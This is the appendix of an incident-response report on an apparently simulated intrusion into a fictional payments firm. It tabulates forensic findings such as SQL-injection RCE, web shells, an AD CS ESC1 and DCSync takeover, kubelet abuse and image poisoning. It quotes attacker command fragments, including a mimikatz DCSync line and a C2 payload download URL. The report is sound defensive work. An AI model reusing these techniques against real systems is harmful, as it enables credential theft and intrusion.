| NF-08 | `ntds.dit` (100,663,296 B) + `SYSTEM` exfil over `f.ASHX` UNC read | dc01→web01→AGW · 20:33:57–20:34:04Z | High |
| NF-09 | Fleet workstation data exfil via `f.ASHX`; response bytes 148,482,215 (~141.6 MiB) | ws01–ws07, web01 · 22:53–23:41Z | High |
| NF-10 | Kubelet API abuse lnx01→k8s02:10250 (~110 MB TLS responses) | lnx01, k8s02 · 22:55–23:01Z | Med-High |
| NF-11 | Shipped Suricata set independently detected the intrusion (curl-to-IP ×39; TGZ ×7; WinRM ×6) | fleet · from 19:11Z | High |
| NF-12 | Attacker infra `37.27.52.19` = `artex.agenticir.si`; Tailscale `artex.tail8bbedf.ts.net` | external | High |
| NF-13 | Egress hosts sent unanswered SYNs (S0) to C2 odd ports; no tunnel completed | lnx01, web01 · 19:52–20:28Z | Medium |
| NF-14 | `57.150.59.97` = Azure Blob (lab backups + pcap shipping), **not** exfil | many · 20:28–23:48Z | High |
| NF-15 | Portal brute-force / credential stuffing: 21,169/21,170 `POST /api/login` 401 | web01 · in-window | High |
| NF-16 | Capture rollover gaps (3–6-minute windows) | egress01, lnx01, k8s02 · 20:22–21:17Z | limitation |

**F.2 Memory findings — `Memory Dumps/` (MF-01…MF-22; MF-15 intentionally unused)**

| ID | Finding | Host | Conf. |
|---|---|---|---|
| MF-01 | postgres backend heap retains `COPY … FROM PROGRAM` payloads (in-memory RCE proof) | lnx01 | direct |
| MF-02 | nginx worker memory holds attacker request lines (`X-Forwarded-For: 37.27.52.19, 10.10.4.4`) | lnx01 | direct |
| MF-03 | Kubelet exec `POST …:10250/run/…/api?cmd=…` resident in mizanpay-api memory | lnx01→k8s02 | direct |
| MF-04 | k3s-agent memory holds 6 kubelet `/run` execs + 2 recon scripts | k8s02 | direct |
| MF-05 | containerd memory holds pod-exec payloads incl. KYC IDOR probe reading `KYC_API_KEY` | k8s02 | direct |
| MF-06 | `settlement-engine:1.4.0` pod spec carries bank creds (SMB `svc_settle`, `\\fs01\…\Settlements`, bank SFTP) | k8s02, fs01 | direct |
| MF-07 | Plaintext Secret `payments/settlement-bank` in k3s-server memory | k8s01 | direct |
| MF-08 | Attacker kubeconfig `/tmp/i267/kc` used for a cluster-wide secret/config dump | lnx01 | direct |
| MF-09 | `kube-system/k8s02.node-password.k3s` touched; RBAC denied for `payments:deployer` | lnx01, k8s02 | direct |
| MF-10 | Attacker backdoor listener `python3 /tmp/up.py 9911` running at collection | lnx01 | direct |
| MF-11 | Direct C2 staging fetch `http://37.27.52.19:8800/lib.tgz` **failed** (`code=000`) | lnx01 | direct |
| MF-12 | Attacker note references `\\fs01\Treasury\Settlements as MIZAN\svc_settle` (business objective) | fs01 | text/inference |
| MF-13 | egress01 memory references lab telemetry (`*.agentic-ir.com`, Key Vault) — anti-misattribution | egress01 | direct |
| MF-14 | ws01 memory: attacker PS collection/exfil script→`put.ASHX`, RunCommand JSON, tooling strings | ws01 | direct |
| MF-16 | dc01 memory: full ESC1→DA chain, `ARTEX-ESC1-*` markers, `ntdsutil` IFM ntds.dit (100,663,296 B) | dc01, ca01 | direct |
| MF-17 | ca01 memory: Rubeus/Certify/mimikatz toolkit, `MizanVPNUser`/`adm.r.cruz` | ca01 | corroborated |
| MF-18 | fs01 memory: `adm.r.cruz` Treasury-share session, k3s/etcd keyspace, post-ex tooling | fs01 | corroborated |
| MF-19 | ws02–ws07 memory: `put.ASHX` collector + mimikatz/LSASS dump (ws02 log 22:09–23:25Z) | ws02–ws07, web01 | direct/corr |
| MF-20 | Consistency meta-finding (cloudadmin ROPC contradiction; host-scoped DCSync) | multiple | mixed |
| MF-21 | dc01 process memory: SYSTEM `RunCommand→cmd→powershell script51.ps1` live at capture | dc01 | direct |
| MF-22 | fs01 process memory: RDP session 2 (`adm.r.cruz` from ws01) 20:39:17Z; Provisioning-Agent re-spawn 23:02:47Z | fs01 | direct |

**F.3 Disk findings — `Forensics Image/` (DF-01…DF-57)**

| ID | Finding | Host / time | Conf. |
|---|---|---|---|
| DF-01 | Attacker `/tmp` toolkit resident on lnx01 (~490 files, uid 110/gid 115) | lnx01 · 19:12Z–00:00Z | direct |
| DF-02 | Postgres table exfil script (`p.sh`/`i.sh`): dump `artx%` tables → tar+base64 → split 18 KB | lnx01 · 20:01Z | direct |
| DF-03 | Unauthenticated kubelet exec steals settlement-engine pod bank keys (`w.sh`/`dump.py`) | lnx01, k8s02 | direct |
| DF-04 | World-readable deploy kubeconfig abused to query k8s API for pods/services/secrets | lnx01, k8s01 | direct |
| DF-05 | Cluster Secrets + ConfigMaps dumped to disk (values redacted) | cluster · 20:31Z; 23:55–23:58Z | direct |
| DF-06 | Rogue pod create/inspect/delete `pentest-hijack-check` via stolen token | k8s01 | direct |
| DF-07 | Container-registry interrogation of poisoned `settlement-engine:1.4.0` manifest/layers/tags | k8s02 · 23:31–23:32Z | direct |
| DF-08 | Hand-rolled LDAP/AD enumeration clients (`ld.py`/`l2.py`) from lnx01 | lnx01→AD · 19:20–19:23Z | direct |
| DF-09 | Scanning + kubelet-exec helper toolkit (`hs.sh`, `kx.sh`, `pc.sh`, `ic.sh`, `c1.sh`) | lnx01, k8s | direct |
| DF-10 | Attacker-operated HTTP upload/exfil endpoint + backdoor (`up.py` → `/tmp/exfil`) | lnx01 · 20:03Z | direct |
| DF-11 | World-readable deploy kubeconfig (`0644`, 1,978 B) — baseline misconfiguration | lnx01, cluster | direct |
| DF-12 | No attacker SSH persistence on lnx01 (`authorized_keys` empty) | lnx01 | direct (neg.) |
| DF-13 | `/tmp/jfSwIh/` root-owned lab packet-capture spool (~5.4 GB) — anti-misattribution | lnx01 · 00:41Z | direct/inference |
| DF-14 | Kubelet `/logs/` arbitrary-file read (path traversal) reads `k3s.yaml` | k8s02/k3s · ~20:55Z | direct |
| DF-15 | Azure RunCommand/waagent handler logs read via the kubelet log channel (`s21.sh`) | k8s02 → Azure | direct |
| DF-16 | Container-registry image poisoning from lnx01 (new layer+config, PUT manifest) | k8s02 registry | direct |
| DF-17 | Cluster RBAC probing with a stolen token (`SelfSubjectRulesReview`) | cluster | direct |
| DF-18 | In-pod ServiceAccount token used to steal the `settlement-bank` Secret | payments ns | direct |
| DF-19 | No rogue systemd/cron/shell persistence on lnx01 | lnx01 | direct (neg.) |
| DF-20 | ASP.NET web shells resident in the upload dir (`y/r/s/sh/e/f/put/srv/srv2.ASHX`) | web01 · 19:36–20:16Z | direct |
| DF-21 | Post-ex tooling binaries staged (mimikatz 2.2.0, Certify, Rubeus, EfsPotato, PrintSpoofer) + hashes | web01 → fleet · 19:41–20:53Z | direct |
| DF-22 | Web-shell exfil drop directory: 1,146 collected files across ws01–ws07 | ws01–ws07, web01 | direct |
| DF-23 | mimikatz `lsadump::dcsync /user:krbtgt` from web01 attempted and **failed** (0x20f7/8439) | dc01, domain | direct |
| DF-24 | Attacker harvested Azure VM `customData`/`unattend.xml` (`bootstrap.ps1`) | web01 · 23:57Z | direct |
| DF-25 | IIS 10.0 W3SVC2 access logs corroborate the wire (shell counts, clients) | web01 | direct |
| DF-26 | IIS logs carry the true attacker `X-Forwarded-For 37.27.52.19` + host-header fuzzing + tool staging | web01 | direct |
| DF-27 | IIS logs archive the whole SQLi exploit timeline (admin takeover + `COPY … FROM PROGRAM` RCE) | web01, lnx01, fleet | direct |
| DF-28 | Poisoned settlement-engine image emits `HIJACK-MARKER-v2` + bank keys/env/SA-token, hourly | k8s02 · 04:15/05:15/06:15Z | direct |
| DF-29 | kyc-docs pod logs show post-exploitation KYC enumeration + path-traversal probes | k8s02 · 19:25Z; 21:24–21:25Z | direct/inference |
| DF-30 | k8s02: no attacker shell; `mzc-*`/`MZC-*` RunCommand & Falco hits are lab | k8s02 · 18:42–19:30Z | direct (neg.) |
| DF-31 | k8s02 retains a capture dir matching the shipped k8s02 PCAPs (provenance) | k8s02 | corroborated |
| DF-32 | k8s01 registry access log documents live poisoning: tag `1.4.0` overwritten 4× | k8s01, k8s02 · 23:02:37–23:37:49Z | direct |
| DF-33 | Layer dissection: clean `settle.py` (2,940 B) replaced by `HIJACK-MARKER-v1` then `-v2` | k8s01 | direct |
| DF-34 | k8s01 = k3s control-plane/registry host; no attacker shell/binary in the guest rootfs | k8s01 | direct (neg.) |
| DF-35 | k8s01 capture spool matches the shipped k8s01 PCAP (provenance) | k8s01 · 23:48Z | corroborated |
| DF-36 | egress01 = lab egress NAT/HAProxy deny proxy; no attacker shell/persistence | egress01 | direct (neg.) |
| DF-37 | Egress policy explicitly allow-lists the C2 IP `37.27.52.19` (whole-IP) | egress01 → fleet | direct |
| DF-38 | HAProxy egress log documents C2 & recon with allow/deny verdicts (C2 allow; recon 403) | lnx01, web01, k8s02 | direct |
| DF-39 | egress01 capture spool = provenance of the shipped egress01 PCAPs | egress01 · 20:22/21:13/23:48Z | corroborated |
| DF-40 | egress01: agents/RunCommand artefacts are lab telemetry, not ARTEX | egress01 | direct |
| DF-41 | ca01 `C:\Temp` holds the attacker Kerberos toolkit (byte-identical to web01) + `adm.kirbi` | ca01 · 21:09–21:11Z | direct |
| DF-42 | ca01 ran the ESC1 pass-the-ticket chain as SYSTEM (Rubeus PTT → `adm.r.cruz` TGT) | ca01, domain · 21:09–21:11Z | direct |
| DF-43 | ca01 RunCommand playbook: CA recon → PTT → failed DCSync → SMB recon → fs01 Treasury discovery | ca01, dc01, fs01 | direct |
| DF-44 | AD CS CA database records ESC1 cert issuance for `adm.r.cruz@corp.mizanchain.com` | ca01, dc01 · ~21:02Z | corroborated |
| DF-45 | ca01: no attacker persistence; `MizanChain` tasks/`ProgramData` are lab | ca01 | direct (neg.) |
| DF-46 | dc01 built credential package `C:\Temp\artx` (hives+lsass.dmp+ntds.dit) and exposed `net share artx` | dc01 · 20:25Z | direct/corr |
| DF-47 | dc01 ESC1 certs issued #11/#12 → `krbtgt` TGT; pass-the-ticket as SYSTEM | dc01, ca01 · 20:53–21:04Z | direct |
| DF-48 | dc01: `krbtgt` DCSync **succeeded locally** (remote attempts had failed) | dc01 · 20:56Z | direct |
| DF-49 | dc01 post-takeover hybrid-identity probing (Entra Connect / Seamless SSO / AADInternals) | dc01 · 21:18–22:26Z | direct/outcome unconf. |
| DF-50 | dc01: no attacker boot persistence; VSS explained by the `ntdsutil` IFM | dc01 | direct (neg.) |
| DF-51 | fs01: operator ran a long RunCommand playbook as SYSTEM (Status 65–202) | fs01 · 21:20:51Z–00:00:49Z | direct |
| DF-52 | fs01: Treasury/Finance/HR/IT/Projects shares harvested → `loot.zip` 2,462,555 B uploaded | fs01 · 23:47–23:55:46Z | direct |
| DF-53 | fs01: hybrid-identity abuse — Provisioning Agent (gMSA) restarted + new Entra app secret added | fs01, Entra | direct |
| DF-54 | fs01: tenant-wide Entra/Graph collection; `cloudadmin` ROPC **fail 50126** | fs01, Entra, M365 | direct |
| DF-55 | fs01: k8s admin kubeconfig theft + failed API pivot (`10.10.3.10:6443` → `code=000`) | fs01, k8s · 23:50–23:53Z | direct |
| DF-56 | fs01: interactive RDP session from ws01 as `MIZAN\adm.r.cruz` (session 2, lock 20:49:40Z) | fs01, ws01 · 20:39:17Z | direct |
| DF-57 | fs01: no attacker boot persistence | fs01 | direct (neg.) |

**F.4 Cross-source correlation (C-01…C-35) and disagreements (D-01…D-10)**

| C-ID | Claim | Verdict |
|---|---|---|
| C-01 | External SQLi against the Internet-facing MizanPay portal (`/Track.aspx`, `/api/track`) | corroborated |
| C-02 | SQLi pivoted to PostgreSQL `COPY … FROM PROGRAM` RCE on lnx01 | corroborated |
| C-03 | Unrestricted upload delivered ASPX/ASHX web shells to web01 | corroborated |
| C-04 | Origin = `37.27.52.19`/`artex.agenticir.si`; 2nd IP `135.116.68.125`; `191.215.36.104`=lab sink | corroborated |
| C-05 | Second-stage tooling pulled from C2/web shell | corroborated |
| C-06 | AD CS ESC1 (`Certify … --template MizanVPNUser`) | corroborated (CA-side issuance) |
| C-07 | Domain admin via ESC1 cert (PKINIT / pass-the-ticket) | corroborated (memory+disk+prior) |
| C-08 | `ntds.dit` extracted from dc01 — **100,663,296 B** | corroborated |
| C-09 | **Remote** DCSync of `krbtgt` **failed** (RPC 1825) from web01 & ca01 | corroborated (host-scoped) |
| C-10 | Lateral movement via unauthenticated kubelet API (`:10250`) | corroborated |
| C-11 | Cluster-wide secret/config theft (ns `payments`, incl. `settlement-bank`) | corroborated |
| C-12 | Registry image poisoning `mizan/settlement-engine:1.4.0` (tag re-point) | corroborated |
| C-13 | Poisoned workload dumps keys/env/SA-token (`HIJACK-MARKER-v2`, hourly) | partially-corroborated |
| C-14 | Fleet-wide workstation exfil via file-read web shell → web01 drop | corroborated |
| C-15 | Cloud re-entry: Azure RunCommand executes as SYSTEM | corroborated |
| C-16 | No durable on-host persistence (no rogue service/cron/Run-key/task/SSH key) | corroborated (negative) |
| C-17 | Egress: C2 **allowed**; other attacker outbound **denied 403** | corroborated (new verdict layer) |
| C-18 | `20.240.246.0` = Azure App Gateway egress identity, not a second attacker host | corroborated |
| C-19 | Treasury/Settlements on fs01 reached as `adm.r.cruz`/`svc_settle` | corroborated |
| C-20 | Business objective = settlement/payment manipulation (intent) | partially-corroborated |
| C-21 | Entra: two permanent Global Admins outside PIM + backdoored apps | **single-source** (cloud only) |
| C-22 | Lab/IR artefacts **NOT** attacker (`57.150.59.97`, Velociraptor, `mzc-*`, spools) | corroborated (negative) |
| C-23 | Network PCAPs originated from per-host capture spools | corroborated |
| C-24 | `cloudadmin` ROPC credential theft | **contradicted** |
| C-25 | Fleet cred harvesting: mimikatz `sekurlsa`, `comsvcs.dll MiniDump` → `lsass.dmp` | corroborated |
| C-26 | CA-side ESC1 weaponisation (cert → Rubeus PTT → failed remote DCSync → SYSTEM via RunCommand) | corroborated |
| C-27 | Attacker learned fs01 Treasury share name from ca01 (`net view`) | corroborated |
| C-28 | **Local DCSync succeeded on dc01** (`krbtgt` + `adm.r.cruz`) | corroborated |
| C-29 | DC loot exposed via attacker-created `net share artx`, pulled by web01 `f.ASHX` | corroborated |
| C-30 | dc01 hybrid-identity **probe** (Entra Connect absent; AADInternals tried; outcome unresolved) | partially-corroborated |
| C-31 | fs01 = **second independent Azure RunCommand pivot** | corroborated |
| C-32 | Objective realised: Treasury/Finance/HR/IT → **`loot.zip` 2,462,555 B** uploaded | corroborated |
| C-33 | Hybrid-identity abuse **executed** (Provisioning Agent restart + new Entra app credential) | corroborated |
| C-34 | Tenant-wide Entra/Graph collection + kubeconfig theft with **failed** k8s API connect (`code=000`) | partially-corroborated |
| C-35 | Interactive **RDP side-session** into fs01 from ws01 as `adm.r.cruz` | corroborated |

| D-ID | Topic | Status |
|---|---|---|
| D-01 | `cloudadmin` ROPC credential theft | **CONTRADICTED** (preserved) |
| D-02 | Treasury balancing figures in scenario text | AMBIGUITY (scenario, not artefact) |
| D-03 | Egress "blocked" vs "allowed" | REFINEMENT (C2 allow-listed) |
| D-04 | `20.240.246.0` attacker host vs App Gateway | RESOLVED (App Gateway) |
| D-05 | Timezone / clock basis differences | Note (labelled occurrence/collection) |
| D-06 | ca01 tooling strings vs actual ca01 activity | Note (staging + CA host, not DCSync) |
| D-07 | Capture rollover gaps (inherited) | Note |
| D-08 | Known cleartext secret in **prior** outputs | Handling note (open remediation) |
| D-09 | "DCSync failed" vs "succeeded" | REFINEMENT (host-scoped, both true) |
| D-10 | fs01 AAD Connect Provisioning Agent pre-installed but operator-controlled | REFINEMENT (anti-misattribution) |

**F.5 Anti-misattribution baseline (explicitly NOT attacker).** `mzc-*`/`MZC-*` RunCommand tooling and
lab-simulation rows; Velociraptor (`velociraptor-client.agenticir.si`); `57.150.59.97` (Azure Blob,
`stmizanbackups`/`stpcap…`); `es/fleet/kibana.agentic-ir.com` telemetry; per-host capture spools
(`/tmp/jfSwIh`, `/tmp/zR0M2U`, `/tmp/TLHFrE`, `/tmp/KrvQgc`); `MizanChain` scheduled tasks and
`C:\ProgramData\MizanChain\` content; `\IT\*` user tasks; `winpmem`; Elastic Agent / Azure Monitor /
`WaAppAgent` / Azure Guest Agent; Defender/EDR detection-rule regex text; generic AV-signature corpus;
managed/JIT RWX `malfind` regions; the AAD Connect Provisioning Agent binaries (pre-installed);
`20.240.246.0` (App Gateway); and the fictional Treasury business note (scenario text).

**F.6 Scope — hosts analysed vs not analysed.** Network: **22/22 captures** parsed (19 run + 3 baseline),
all 15 hosts covered. Memory: **11 Windows images + 4 Linux process archives**; structural Volatility only
ws01/dc01/fs01; web01/ca01 strings-only; no Windows hash/lsadump. Disk: **8 of 15 hosts staged**
(lnx01, web01, k8s01, k8s02, egress01, ca01, dc01, fs01); **ws01–ws07 skipped** (evidenced from memory,
the wire and the web01 exfil drop).

---

*End of report. Original investigation artefacts (findings F0–F28, timeline, ATT&CK mapping, entity
inventory, data-source inventory, reproducible queries, and the Q&A deliverable) are preserved under
`investigation/` and are the authoritative source of per-finding provenance.*
